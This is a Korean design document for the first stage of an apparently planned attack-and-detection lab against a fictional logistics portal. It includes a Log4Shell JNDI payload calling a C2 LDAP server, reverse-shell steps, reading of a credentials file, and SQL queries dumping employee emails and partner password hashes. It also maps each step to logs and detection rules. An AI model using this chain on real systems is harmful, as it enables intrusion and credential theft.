# 1단계 — 웹 침투(Log4Shell) · 내부 DB 정보 수집 (① · ①-2)

> **담당:** R-ATK (+ R-AWS 지원) · **코드:** `attack/stage1-log4shell-db/` (`log4shell-jndi-exploit.sh`, `db-enum-webapp-user.sql`) · **근거:** `project-plan.md` §3 · **상태:** 설계 확정 (기준일 2026-12-07)
> **ATT&CK:** T1190, T1059.004, T1552.001, T1078, T1213, T1589.002

## 1. 목표와 성공 조건

| # | 목표 | 성공 조건 |
| --- | --- | --- |
| 1 | 배송 포털 웹 EC2에서 원격 명령 실행 | `skylogis`(uid 1500) 권한 셸 확보 |
| 2 | DB 자격증명 탈취 | `/etc/skylogis/application.properties`에서 `webapp_user` / 비밀번호 획득 |
| 3 | 내부 DB 조회 (①-2) | WireGuard 경유 `SKY-DB01:3306` 접속, `employees` 20명 이메일·부서 확보 |
| 4 | 접근 한계 확인 | `shipment_recipients` 조회 시 `ERROR 1142` → 추가 침투 동기 |

## 2. 전제 조건

| 항목 | 상태 | 확인 문서 |
| --- | --- | --- |
| 포털 Log4j 2.14.1, `jvm.env` `trustURLCodebase=true` | 기준선 | `01-infra/cloud-aws-web-dmz.md` §4 |
| `/api/shipments`가 `X-Api-Version`·`User-Agent`·`trackingNo`를 로깅 | 기준선 | 동일 §4.1 |
| 웹 SG Egress 1~4단계 전체 허용 | 기준선 | 동일 §3 |
| ALB SG에 Kali 공인 IP `/32` 등록 | 실습일 갱신 | `safety-checklist.md` §2 |
| `OPT_WG` G1 허용(웹→DB 3306) | 기준선 | `onprem-pfsense-suricata.md` §3 |
| C2 EC2 `skylogis-c2-ec2`(`10.30.10.20`, EIP) + Kali SSH 리버스 터널 | 확정 (D-32) | 웹 EC2 → C2 EC2 VPC 로컬 경로. Kali가 `ssh -R` 터널로 1389·8888·4444 중계 |

## 3. 수행 절차

```mermaid
sequenceDiagram
  autonumber
  participant K as Kali
  participant ALB as ALB
  participant W as 웹 EC2 Spring
  participant C2 as skylogis-c2-ec2 10.30.10.20
  participant FW as SKY-FW01
  participant DB as SKY-DB01
  K->>ALB: GET /api/shipments + JNDI 페이로드 헤더
  ALB->>W: 전달 · Nginx 경유
  W->>W: Log4j가 헤더 로깅 → JNDI lookup
  W->>C2: LDAP 질의 10.30.10.20:1389 (VPC 로컬)
  C2-->>W: 원격 클래스 참조 (SSH 터널 → Kali)
  W->>C2: 리버스셸 10.30.10.20:4444 (VPC 로컬)
  K->>W: application.properties 열람 (C2 터널 경유)
  W->>FW: webapp_user 접속 · WireGuard
  FW->>DB: 3306 · G1 허용
  DB-->>W: employees 20명
  W->>DB: SELECT password_hash FROM partner_accounts
  DB-->>W: 파트너 bcrypt 해시
  W->>DB: SELECT shipment_recipients
  DB-->>W: ERROR 1142
```

| 행위 ID | 행위 | 경로 | 비고 |
| --- | --- | --- | --- |
| A1-01 | 정상 배송 조회로 포털 응답·헤더 확인 | Kali → ALB 443 | 정찰 기준 요청 |
| A1-02 | JNDI 페이로드를 `X-Api-Version` 헤더(우선) 또는 `User-Agent`, URL 인코딩 `trackingNo`로 전송 | Kali → ALB → Nginx → Spring | 쿼리 파라미터는 반드시 URL 인코딩(Tomcat 400 회피) |
| A1-03 | 웹 EC2가 C2 EC2의 LDAP 참조 서버에 질의 → 원격 클래스 로드 → 리버스셸 | 웹 EC2(`10.30.20.10`) → C2 EC2(`10.30.10.20`:1389·8888·4444) VPC 로컬 경로. C2 EC2 ← SSH 리버스 터널 ← Kali | JNDI 페이로드: `${jndi:ldap://10.30.10.20:1389/...}`. 셸 연결만 수행 |
| A1-04 | 셸 정찰: `id`, `hostname`, `ip a`, 프로세스·네트워크 확인 | 웹 EC2 내부 | auditd `web_app_exec` 발생 |
| A1-05 | `cat /etc/skylogis/application.properties` → `webapp_user` 획득 | 웹 EC2 내부 | auditd `skylogis_cred_access` |
| A1-06 | 리버스셸에서 EC2의 `mysql` 클라이언트로 DB 접속 → `SHOW TABLES;` | 웹 EC2 → WireGuard → `SKY-FW01` → `SKY-DB01:3306` | 출발지 `10.30.20.10`으로 기록됨. auditd `web_app_exec`에 `mysql` 프로세스 |
| A1-07 | `SELECT employee_no, employee_name, department, work_email FROM employees;` | 동일 | 피싱 수신자·사칭 대상 선정 근거. 포털은 물류운영팀만 보이는 `v_partner_manager`를 쓰지만, 회수되지 않은 `employees` 권한으로 경영지원팀까지 확보 (D-47) |
| A1-08 | `SELECT * FROM shipment_recipients LIMIT 1;` → `ERROR 1142` | 동일 | 접근 한계 확인 (화면 캡처) |
| A1-09 | `partners`·`shipments` 조회, API 서버(`10.20.30.30:5000`) 존재 확인 | 동일 | `application.properties`의 API 주소 노출 |
| A1-10 | `SELECT login_id, password_hash FROM partner_accounts;` → 전 파트너 bcrypt 해시 덤프 | 동일 | 포털 인증용으로 남은 `webapp_user` 전체 SELECT를 악용한 과다권한 exfil(D-52). bcrypt cost 12라 크랙은 불가하나 해시 유출 아티팩트로 성립, 5단계에 SELECT 회수 |

> C2 EC2 상시 가동(D-43)이므로 SSH 리버스 터널만 유지하면, 필요 시 동일 JNDI 페이로드 재전송으로 셸을 재획득할 수 있다. 셸은 이후 4단계(포털 파일 교체)까지 사용한다.

## 4. 남는 증거

| 위치 | 로그 / 아티팩트 | 확인 포인트 |
| --- | --- | --- |
| 웹 EC2 | `/var/log/nginx/skylogis_access.json` | `api_version_hdr`·`user_agent`·`uri`의 `${jndi:` 또는 `%24%7Bjndi`, `client_ip` = Kali, `request_id` |
| 웹 EC2 | `/var/log/skylogis/app.log` | 같은 `req=`의 JNDI 문자열 로깅, 예외 스택 |
| 웹 EC2 | auditd `web_app_exec` | `java` → `sh`/`bash` → `id`·`cat`·`mysql` 프로세스 체인 (`ppid`, `exe`) |
| 웹 EC2 | auditd `skylogis_cred_access` | `application.properties` 읽기 (`comm=cat`, `uid=1500`) |
| AWS | S3 `r53-query/` | 콜백 도메인 DNS 질의 (도메인 사용 시) |
| AWS | S3 `vpc-flow-web/`, `vpc-flow-gw/` | 웹 → 외부 콜백 IP:1389·리버스셸 포트 `ACCEPT` |
| AWS | S3 `alb-access/` | Kali 공인 IP, `trace_id`, 요청 시각(`request_creation_time`) |
| 경계 | Suricata `DC` 인터페이스 EVE | `10.30.20.10 → 10.20.30.20:3306` 연결, 평문 SQL 페이로드 (기본 룰 경보는 없을 수 있음) |
| 경계 | `filterlog` | (A1-09에서 허용되지 않은 포트 탐색 시) `OPT_WG` 기본 차단 |
| DB | `/var/log/mysql/general.log` | `Connect webapp_user@10.30.20.10`, `SHOW TABLES`, `SELECT … FROM employees`, `SELECT … FROM partner_accounts`, 1142 오류 |
| Wazuh | `wazuh-archives-*` | 위 이벤트의 중앙 사본 (agent 001·004, syslog) |

## 5. 기대 결과와 검증 연계

| 시험 ID | 행위 | 룰 OFF 기대 | 룰 ON 기대 (5단계) |
| --- | --- | --- | --- |
| V1-01 | 헤더 JNDI 주입 | 셸 획득, 가시화 룰 `100090` 이벤트만 | Wazuh `100101`/`100102` 경보 + 콜백·DNS 질의 0건 (Log4j 2.17.2) |
| V1-02 | 쿼리 JNDI 주입 | 동일 | `100100` 경보 + 입력 검증 `400` |
| V1-03 | 설정파일 평문 열람 | 비밀번호 획득 | 파일에 비밀번호 없음, `skylogis_cred_access` 경보 |
| V1-04 | 웹→DB `employees` 조회 | 20행 반환 | `ERROR 1142` (최소권한) + Suricata 경보 |
| V1-05 | 비-443 외부 콜백 | 연결 성공 | `vpc-flow-web/` `REJECT`, `IPAddressDeny` |
| V1-06 | `partner_accounts` 해시 덤프 | 전 파트너 bcrypt 해시 반환 | `ERROR 1142` (`webapp_user` SELECT 회수, D-52) + Suricata 경보 |

## 6. 안전 수칙

- 페이로드는 리버스셸 연결 외 동작(파일 삭제·추가 다운로드·스캔)을 하지 않는다.
- LDAP 참조 서버·HTTP 서버·리스너는 실습 시간에만 켜고, Kali 공인 IP 외 접근을 막는다.
- JNDI 문자열은 우리 포털 도메인(`skylogis.co`)에만 보낸다.
